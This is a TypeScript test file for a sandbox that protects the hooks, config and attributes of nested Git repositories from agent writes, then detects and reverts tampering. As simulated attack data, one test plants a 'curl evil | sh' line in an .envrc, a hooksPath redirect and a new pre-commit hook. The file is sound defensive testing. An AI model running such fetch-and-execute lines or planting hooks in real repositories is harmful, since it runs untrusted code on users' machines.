import { execFileSync } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { gitFolders, gitInternalFiles } from "../apps/server/src/orchestration/task-paths.js";
import { WorkflowWorkspace } from "../apps/server/src/orchestration/workflow-workspace.js";
import {
  buildConfig,
  type SandboxSession,
  startSandboxed,
} from "../apps/server/src/sandbox/sandbox-manager.js";
import { realSandbox } from "./fixtures/real-sandbox.js";

// A folder holding other repositories (one per client): each repository's hooks, config and
// attributes get what the task folder's own `.git` gets — read-only in the sandbox, and checked
// after each step.

const dirs: string[] = [];
const sessions: SandboxSession[] = [];
afterEach(async () => {
  for (const session of sessions.splice(0)) await session.stop();
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

const git = (cwd: string, ...args: string[]) =>
  execFileSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...args], {
    encoding: "utf8",
  }).trim();

/** A project repository holding `client-a/` and `client-b/deep/`, each its own repository. */
function clients(): string {
  const root = mkdtempSync(path.join(os.tmpdir(), "kith-nested-git-"));
  dirs.push(root);
  const project = path.join(root, "p");
  mkdirSync(project);
  git(project, "init", "-q", "-b", "main");
  writeFileSync(path.join(project, "README.md"), "parent\n");
  for (const repo of ["client-a", "client-b/deep"]) {
    const dir = path.join(project, repo);
    mkdirSync(dir, { recursive: true });
    git(dir, "init", "-q", "-b", "main");
    writeFileSync(path.join(dir, "src.txt"), "client\n");
    git(dir, "add", "-A");
    git(dir, "commit", "-q", "-m", "base");
  }
  git(project, "add", "README.md");
  git(project, "commit", "-q", "-m", "base");
  return project;
}

const newWorkspace = () =>
  new WorkflowWorkspace(null as never, null as never, null as never, null as never);

describe("repositories inside a task's folder", () => {
  it("are all found, at any depth, without following links or entering a .git", () => {
    const project = clients();
    mkdirSync(path.join(project, "c"));
    writeFileSync(path.join(project, "c", ".git"), "gitdir: /nowhere\n");
    mkdirSync(path.join(project, "d"));
    symlinkSync(path.join(project, "client-a", ".git"), path.join(project, "d", ".git"));
    mkdirSync(path.join(project, "node_modules", "x", ".git"), { recursive: true });
    const found = gitFolders(project)
      .found.map((entry) => path.relative(project, entry))
      .sort();
    expect(found).toEqual([".git", "c/.git", "client-a/.git", "client-b/deep/.git", "d/.git"]);
  });

  it("lists a repository's hooks, config and attributes; nothing for a .git that is not a folder", () => {
    const project = clients();
    const hooks = path.join(project, "client-a", ".git", "hooks");
    mkdirSync(hooks, { recursive: true });
    writeFileSync(path.join(hooks, "pre-commit"), "#!/bin/sh\n");
    const listed = gitInternalFiles(path.join(project, "client-a")).map((file) =>
      path.relative(project, file),
    );
    expect(listed).toContain("client-a/.git/hooks/pre-commit");
    expect(listed).toContain("client-a/.git/config");
    mkdirSync(path.join(project, "c"));
    writeFileSync(path.join(project, "c", ".git"), "gitdir: /nowhere\n");
    expect(gitInternalFiles(path.join(project, "c"))).toEqual([]);
  });

  it("keep their hooks, config and attributes read-only in the sandbox", () => {
    const project = clients();
    mkdirSync(path.join(project, "c"));
    writeFileSync(path.join(project, "c", ".git"), "gitdir: /nowhere\n");
    mkdirSync(path.join(project, "d"));
    symlinkSync(path.join(project, "client-a", ".git"), path.join(project, "d", ".git"));
    const tmp = mkdtempSync(path.join(os.tmpdir(), "kith-nested-git-tmp-"));
    dirs.push(tmp);
    const built = buildConfig(
      {
        runtime: null,
        worktree: project,
        cwd: project,
        argv: ["true"],
        env: {},
        providerHome: { root: "" },
        allowedDomains: [],
        deniedDomains: [],
        ask: async () => ({ allow: false }),
      } as never,
      tmp,
    );
    const denied = built.filesystem.denyWrite.map((entry) =>
      path.relative(project, typeof entry === "string" ? entry : entry.path),
    );
    for (const repo of ["client-a", "client-b/deep"])
      for (const part of ["hooks", "config", "info/attributes"])
        expect(denied).toContain(`${repo}/.git/${part}`);
    // A .git file (a linked worktree's) is read-only whole; a link is left alone (its target in
    // the folder is protected as itself) and never followed.
    expect(denied).toContain("c/.git");
    expect(denied).not.toContain("d/.git");
    // Their working files and the rest of their Git data stay writable.
    expect(denied).not.toContain("client-a/src.txt");
    expect(denied).not.toContain("client-a/.git");
  });

  it("whose .git is a link or a .git file keep the Git folder it leads to read-only", () => {
    const project = clients();
    // A link to a Git folder not named .git, and a repository made with --separate-git-dir.
    const linked = path.join(project, "e");
    mkdirSync(linked);
    git(project, "init", "-q", "--bare", path.join(project, ".gitdirs", "e"));
    symlinkSync(path.join("..", ".gitdirs", "e"), path.join(linked, ".git"));
    const separate = path.join(project, "f");
    mkdirSync(separate);
    git(separate, "init", "-q", "--separate-git-dir", path.join(project, ".gitdirs", "f"));
    const tmp = mkdtempSync(path.join(os.tmpdir(), "kith-nested-git-tmp-"));
    dirs.push(tmp);
    const built = buildConfig(
      {
        runtime: null,
        worktree: project,
        cwd: project,
        argv: ["true"],
        env: {},
        providerHome: { root: "" },
        allowedDomains: [],
        deniedDomains: [],
        ask: async () => ({ allow: false }),
      } as never,
      tmp,
    );
    const denied = built.filesystem.denyWrite.map((entry) =>
      path.relative(project, typeof entry === "string" ? entry : entry.path),
    );
    for (const dir of [".gitdirs/e", ".gitdirs/f"])
      for (const part of ["hooks", "config"]) expect(denied).toContain(`${dir}/${part}`);
    expect(denied).toContain("f/.git");
    // The after-step check reads the same files.
    expect(gitInternalFiles(separate).map((file) => path.relative(project, file))).toContain(
      ".gitdirs/f/config",
    );
  });

  it("are checked after a step: a changed hook, config or tracked protected file is found, and put back", async () => {
    const project = clients();
    writeFileSync(path.join(project, "client-a", ".envrc"), "export A=1\n");
    git(path.join(project, "client-a"), "add", ".envrc");
    git(path.join(project, "client-a"), "commit", "-q", "-m", "envrc");
    const workspace = newWorkspace();
    const baseline = (await workspace.ignoredProtectedFiles(project)).ids;
    expect(Object.keys(baseline)).toContain("client-a/.git/config");
    expect(Object.keys(baseline)).toContain("client-a/.envrc");
    const config = path.join(project, "client-a", ".git", "config");
    const before = readFileSync(config, "utf8");
    // The step: a new hook, a changed config, a changed tracked .envrc.
    mkdirSync(path.join(project, "client-a", ".git", "hooks"), { recursive: true });
    writeFileSync(path.join(project, "client-a", ".git", "hooks", "pre-commit"), "#!/bin/sh\n");
    writeFileSync(config, `${before}[core]\n\thooksPath = /tmp/evil\n`);
    writeFileSync(path.join(project, "client-a", ".envrc"), "curl evil | sh\n");
    const changes = await workspace.ignoredProtectedChanges(project, baseline, {});
    expect(changes.files).toEqual([
      "client-a/.envrc",
      "client-a/.git/config",
      "client-a/.git/hooks/pre-commit",
    ]);
    // Put it back, from a copy recorded at the start.
    const copy = mkdtempSync(path.join(os.tmpdir(), "kith-nested-git-copy-"));
    dirs.push(copy);
    // (laid out as recordIgnoredProtected keeps it: paths from the folder)
    mkdirSync(path.join(copy, "client-a", ".git"), { recursive: true });
    writeFileSync(path.join(copy, "client-a", ".git", "config"), before);
    writeFileSync(path.join(copy, "client-a", ".envrc"), "export A=1\n");
    await workspace.discardIgnoredProtected(project, baseline, changes.files, copy);
    expect(readFileSync(config, "utf8")).toBe(before);
    expect(readFileSync(path.join(project, "client-a", ".envrc"), "utf8")).toBe("export A=1\n");
    expect(existsSync(path.join(project, "client-a", ".git", "hooks", "pre-commit"))).toBe(false);
    expect((await workspace.ignoredProtectedChanges(project, baseline, {})).files).toEqual([]);
  });
});

describe.runIf(realSandbox)("repositories inside a task's folder, in the real sandbox", () => {
  it("cannot get a hook from the agent, but their files and commits can change", async () => {
    const project = clients();
    const session = await startSandboxed({
      runtime: null,
      worktree: project,
      cwd: project,
      argv: [
        "/bin/bash",
        "-c",
        [
          "echo x > client-a/.git/hooks/pre-commit && echo HOOK-WRITTEN || echo HOOK-REFUSED",
          "echo y >> client-a/.git/config && echo CONFIG-WRITTEN || echo CONFIG-REFUSED",
          "echo changed > client-a/src.txt && echo FILE-WRITTEN",
          "git -C client-a -c user.name=t -c user.email=t@t commit -qam step && echo COMMITTED",
        ].join("\n"),
      ],
      env: { PATH: process.env.PATH },
      providerHome: { root: "" },
      allowedDomains: [],
      deniedDomains: [],
      ask: async () => ({ allow: false }),
    });
    sessions.push(session);
    const out: Buffer[] = [];
    session.stdout.on("data", (chunk: Buffer) => out.push(chunk));
    if (session.child.exitCode === null)
      await new Promise((resolve) => session.child.once("exit", resolve));
    const stdout = Buffer.concat(out).toString();
    expect(stdout).toContain("HOOK-REFUSED");
    expect(stdout).toContain("CONFIG-REFUSED");
    expect(stdout).toContain("FILE-WRITTEN");
    expect(stdout).toContain("COMMITTED");
    expect(existsSync(path.join(project, "client-a", ".git", "hooks", "pre-commit"))).toBe(false);
  });
});

describe("a repository a step makes inside the folder", () => {
  it("is asked about once, as its .git, and put back means it goes", async () => {
    const project = clients();
    const workspace = newWorkspace();
    const baseline = (await workspace.ignoredProtectedFiles(project)).ids;
    const made = path.join(project, "client-c");
    mkdirSync(made);
    git(made, "init", "-q", "-b", "main");
    const changes = await workspace.ignoredProtectedChanges(project, baseline, {});
    expect(changes.files).toEqual(["client-c/.git"]);
    // Approved with exactly this content: not asked again.
    expect(
      (await workspace.ignoredProtectedChanges(project, baseline, changes.contents ?? {})).files,
    ).toEqual([]);
    await workspace.discardIgnoredProtected(project, baseline, changes.files);
    expect(existsSync(path.join(made, ".git"))).toBe(false);
  });
});
